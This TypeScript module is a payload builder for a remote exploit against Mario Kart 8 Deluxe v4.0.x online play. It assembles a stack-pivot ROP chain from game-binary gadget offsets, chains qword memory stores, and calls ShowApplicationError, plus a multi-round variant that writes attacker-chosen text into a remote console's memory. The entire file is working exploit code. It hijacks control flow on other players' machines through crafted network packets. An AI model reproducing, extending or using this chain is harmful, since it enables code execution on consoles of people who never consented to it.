/**
 * MK8DX v4.0.0 / v4.0.1 L-3 ROP payload builder.
 * Pure buffer manipulation only; no sockets or timers in this module.
 *
 * Default clean-display variant: block-write32 N-1/L-3 rounds + call trampoline
 * (agent313). Legacy stack-pivot display builder retained only for historical
 * unit vectors and is not used by the default exploit flow.
 */

import { MAX_APPLICATION_ERROR_TEXT } from "../../core/constants.ts";
import { checkU64 } from "../../core/check.ts";
import {
  buildApplicationErrorArg,
  maxTextLengthForStoreBudget,
  planApplicationErrorArgRounds,
  type ApplicationErrorArgChunk
} from "../../core/error_arg.ts";
import { protoHeader } from "../../core/wire.ts";
import type { VersionProfile } from "../types.ts";
import { buildN1SurvivableDisplayPacket, type V4DisplayRoundKind } from "./packets.ts";
import { V400_L3_BODY_LEN, V400_PROFILE } from "./profile.ts";

/** ROP stack geometry inside the L-3 body (matches ryu401_hello.py / 401-N §6.2). */
const ROP_G2_FRAME_OFFSET = 0x3c;
const ROP_FIRST_CALL_FRAME_OFFSET = 0x7c;
const ROP_FRAME_SIZE = 0x50;

export interface L3RopBuildResult {
  payload: Buffer;
  body: Buffer;
  framesUsed: number;
  maxFrames: number;
  storeCount: number;
  textBytes: Buffer;
  /** Fallback park loop after ShowApplicationError returns (legacy ROP builder). */
  park?: bigint;
  version?: number;
  /** V4 clean-display round variant (agent313 §2/§3.2). */
  cleanDisplay?: boolean;
  displayKind?: V4DisplayRoundKind;
  displayRound?: number;
  displayTotalRounds?: number;
  displayChunks?: number;
  displayCount?: number;
  includeDisplay?: boolean;
}

export function maxRopFrames(): number {
  return Math.floor((V400_L3_BODY_LEN - ROP_FIRST_CALL_FRAME_OFFSET) / ROP_FRAME_SIZE);
}

export function maxTextLengthForBothFields(): number {
  return maxTextLengthForStoreBudget(maxRopFrames() - 1);
}

function buildL3Header(body: Buffer): void {
  body[0] = 0x20;
  body[1] = 0;
  body.writeUInt32BE(0x1000, 4);
  body[8] = 2;
  body[9] = 0;
  body[10] = 1;
  body[11] = 249;
}

function wrapL3Payload(body: Buffer): Buffer {
  // L-3 payload: dummy submessage at o=0, MeshProtocol 0x1800 at o=0x18.
  const payload = Buffer.alloc(0x30 + body.length);
  protoHeader(0, 0x7777).copy(payload, 0x00);
  protoHeader(body.length, 0x1800).copy(payload, 0x18);
  body.copy(payload, 0x30);
  return payload;
}

/**
 * Build the full L-3 MeshProtocol type 0x20 payload carrying the validated
 * stack-pivot + qword-store + ShowApplicationError ROP chain (body 0x3fc).
 *
 * Body header: [0]=0x20, [1]=0, version=0x1000 (BE32 at +4), [8]=2, [9]=0,
 * [10]=1, [11]=249 (P1 idx 249 -> Big1+0x8f8).
 */
export function buildL3RopPayload(
  text: string,
  mainBase: bigint,
  profile: VersionProfile = V400_PROFILE
): L3RopBuildResult {
  checkU64(mainBase, "mainBase");
  const { stores, textBytes } = buildApplicationErrorArg(text);
  const maxFrames = maxRopFrames();
  const framesUsed = stores.length + 1; // stores + final ShowApplicationError call
  if (framesUsed > maxFrames) {
    const maxSupported = maxTextLengthForBothFields();
    throw new RangeError(
      `Text ${JSON.stringify(text)} (${textBytes.length} bytes) requires ${stores.length} qword store ` +
        `frames + 1 call frame = ${framesUsed} frames, but the 0x${V400_L3_BODY_LEN.toString(16)}-byte L-3 body ` +
        `fits at most ${maxFrames} call frames (max ${maxFrames - 1} stores). ` +
        `Maximum ASCII text writing both dialog and full-screen messages is ${maxSupported} bytes. ` +
        `The ApplicationErrorArg fields themselves hold up to 0x${MAX_APPLICATION_ERROR_TEXT.toString(16)} bytes, ` +
        `but the validated qword-store ROP chain has no bulk-copy gadget and is frame-limited.`
    );
  }

  const body = Buffer.alloc(V400_L3_BODY_LEN);
  buildL3Header(body);

  const abs = (offset: number): bigint => checkU64(mainBase + BigInt(offset), "code address");
  const G1 = abs(profile.offsets.popG1);
  const G2 = abs(profile.offsets.popG2);
  const G3 = abs(profile.offsets.callG3);
  const STORE = abs(profile.offsets.storeX1);
  const TARGET = abs(profile.offsets.showApplicationError);
  const PARK = abs(profile.offsets.parkLoop);
  const S = abs(profile.offsets.scratch);

  // Invoker/pivot epilogue values (B+0x0c..B+0x23) then G1 -> G2.
  body.writeBigUInt64LE(0n, 0x0c);
  body.writeBigUInt64LE(0n, 0x1c);
  body.writeBigUInt64LE(G1, 0x24); // [B+0x24] = first PC after pivot
  body.writeBigUInt64LE(0n, 0x2c); // G1 x29
  body.writeBigUInt64LE(G2, 0x34); // G1 x30 -> G2

  // G2 frame at B+0x3c: x22=STORE, x19=S (dest0), x30=G3.
  const S0 = ROP_G2_FRAME_OFFSET;
  body.writeBigUInt64LE(STORE, S0 + 0x10);
  body.writeBigUInt64LE(S, S0 + 0x28);
  body.writeBigUInt64LE(G3, S0 + 0x38);

  // One 0x50-byte G3 call frame per qword store.
  for (let k = 0; k < stores.length; k += 1) {
    const base = ROP_FIRST_CALL_FRAME_OFFSET + k * ROP_FRAME_SIZE;
    body.writeBigUInt64LE(stores[k].value, base + 0x18); // x1 = value
    const isLastStore = k === stores.length - 1;
    const nextTarget = isLastStore ? TARGET : STORE;
    const nextX19 = isLastStore ? S : checkU64(S + BigInt(stores[k + 1].offset), "scratch store address");
    body.writeBigUInt64LE(nextTarget, base + 0x20); // next x22
    body.writeBigUInt64LE(nextX19, base + 0x38); // next x19
    body.writeBigUInt64LE(G3, base + 0x48); // next PC = G3
  }

  // Final call frame: G3 calls ShowApplicationError(S) via x22, then parks.
  const finalBase = ROP_FIRST_CALL_FRAME_OFFSET + stores.length * ROP_FRAME_SIZE;
  body.writeBigUInt64LE(0n, finalBase + 0x18); // x1 arbitrary
  body.writeBigUInt64LE(PARK, finalBase + 0x48); // next PC after target returns
  const bodyEnd = finalBase + ROP_FRAME_SIZE;
  if (bodyEnd > body.length) {
    throw new Error(`Internal error: ROP frames end at 0x${bodyEnd.toString(16)} beyond body`);
  }

  return {
    payload: wrapL3Payload(body),
    body,
    framesUsed,
    maxFrames,
    storeCount: stores.length,
    textBytes,
    park: PARK
  };
}

export interface L3DisplayRoundInput {
  mainBase: bigint;
  profile?: VersionProfile;
  /** 12-byte chunks for writer records, 0..3 entries. */
  chunks: Buffer[];
  /** 0x1000 + roundIndex (strictly increasing across L-3 packets). */
  version: number;
  /** True on the final round; display record index = chunks.length. */
  includeDisplay: boolean;
}

/**
 * Build one V4 clean-display L-3 round body (agent313 §2.3, body_len=0x3fc):
 *   [0]=0x20, [1]=1, [2]=0, [4..7]=BE32(version), [8]=2, [9]=0,
 *   [10]=count (writers + optional display, 1..3), [11]=249;
 *   writer chunk i copied to body[0x0c+0x48*i .. +0x0b];
 *   status bytes body[0x52+0x48*i]=0 for active records; rest zero.
 * Wrapped with dummy proto 0x7777 at 0 / Mesh 0x1800 len body.length at
 * 0x18 / body at 0x30 -> payload 0x42c.
 */
export function buildL3DisplayPayload(input: L3DisplayRoundInput): L3RopBuildResult {
  const { mainBase, chunks, version, includeDisplay } = input;
  checkU64(mainBase, "mainBase");
  if (chunks.length > 3) {
    throw new RangeError(`V4 display L-3 round supports at most 3 writer chunks, got ${chunks.length}`);
  }
  const count = chunks.length + (includeDisplay ? 1 : 0);
  if (count < 1 || count > 3) {
    throw new RangeError(
      `V4 display L-3 round active record count must be 1..3, got ${count} (writers=${chunks.length}, includeDisplay=${includeDisplay})`
    );
  }
  if (!Number.isInteger(version) || version < 0 || version > 0xffffffff) {
    throw new RangeError(`V4 display L-3 body version out of u32 range: ${version}`);
  }
  for (let i = 0; i < chunks.length; i += 1) {
    if (chunks[i].length !== 12) {
      throw new RangeError(`V4 display L-3 chunk ${i} must be 12 bytes, got ${chunks[i].length}`);
    }
  }
  const body = Buffer.alloc(V400_L3_BODY_LEN);
  body[0] = 0x20;
  body[1] = 1;
  body[2] = 0;
  body.writeUInt32BE(version, 4);
  body[8] = 2;
  body[9] = 0;
  body[10] = count;
  body[11] = 249;
  for (let i = 0; i < chunks.length; i += 1) {
    chunks[i].copy(body, 0x0c + i * 0x48);
  }
  for (let i = 0; i < count; i += 1) {
    body[0x52 + i * 0x48] = 0;
  }
  return {
    payload: wrapL3Payload(body),
    body,
    framesUsed: 0,
    maxFrames: maxRopFrames(),
    storeCount: 0,
    textBytes: Buffer.alloc(0),
    cleanDisplay: true,
    version,
    displayChunks: chunks.length,
    displayCount: count,
    includeDisplay
  };
}

export const buildL3SurvivableDisplayPayload = buildL3DisplayPayload;

export interface V4DisplayRoundPlan {
  kind: V4DisplayRoundKind;
  roundIndex: number;
  totalRounds: number;
  chunks: ApplicationErrorArgChunk[];
  version: number;
  /** Sequence offset to add to the exploit's base L3_SEQ. */
  seqOffset: bigint;
  dests: bigint[];
  includeDisplay: boolean;
  displayRecord?: number;
  n1: Buffer;
  body: Buffer;
  payload: Buffer;
  l3Result: L3RopBuildResult;
}

export interface V4DisplayPlan {
  mainBase: bigint;
  profile: VersionProfile;
  arg: Buffer;
  textBytes: Buffer;
  chunks: ApplicationErrorArgChunk[];
  scratchRelative: bigint;
  scratchAbs: bigint;
  totalRounds: number;
  rounds: V4DisplayRoundPlan[];
}

/**
 * Build the complete V4 clean-return custom-text display plan (agent313
 * §2.3/§2.4): 12-byte ApplicationErrorArg chunks -> W3 full rounds + final
 * F0/F1/F2 display round. Each round carries its N-1 browse staging packet
 * and wrapped L-3 display body (version 0x1000+roundIndex).
 */
export function buildV4SurvivableDisplayPlan(
  text: string,
  mainBase: bigint,
  profile: VersionProfile = V400_PROFILE,
  scratchRelative?: bigint
): V4DisplayPlan {
  checkU64(mainBase, "mainBase");
  const scratchRel = scratchRelative ?? BigInt(profile.offsets.scratch);
  const scratchAbs = checkU64(mainBase + scratchRel, "display scratch");
  const planned = planApplicationErrorArgRounds(text);
  const totalRounds = planned.rounds.length;
  const rounds: V4DisplayRoundPlan[] = [];
  for (let roundIndex = 0; roundIndex < totalRounds; roundIndex += 1) {
    const plannedRound = planned.rounds[roundIndex];
    const includeDisplay = roundIndex === totalRounds - 1;
    const chunks = plannedRound.chunks;
    const dests: bigint[] = [];
    for (const chunk of chunks) {
      const dest = checkU64(scratchAbs + BigInt(chunk.offset) - 0x30n, "display chunk dest");
      dests.push(dest);
    }
    const n1 = buildN1SurvivableDisplayPacket({
      mainBase,
      profile,
      kind: plannedRound.kind,
      scratchAbs,
      dests
    });
    const version = 0x1000 + roundIndex;
    const l3Result = buildL3DisplayPayload({
      mainBase,
      profile,
      chunks: chunks.map((chunk) => Buffer.from(chunk.bytes)),
      version,
      includeDisplay
    });
    l3Result.displayKind = plannedRound.kind;
    l3Result.displayRound = roundIndex;
    l3Result.displayTotalRounds = totalRounds;
    rounds.push({
      kind: plannedRound.kind,
      roundIndex,
      totalRounds,
      chunks,
      version,
      seqOffset: BigInt(roundIndex),
      dests,
      includeDisplay,
      displayRecord: includeDisplay ? chunks.length : undefined,
      n1,
      body: l3Result.body,
      payload: l3Result.payload,
      l3Result
    });
  }
  return {
    mainBase,
    profile,
    arg: planned.arg,
    textBytes: planned.textBytes,
    chunks: planned.chunks,
    scratchRelative: scratchRel,
    scratchAbs,
    totalRounds,
    rounds
  };
}
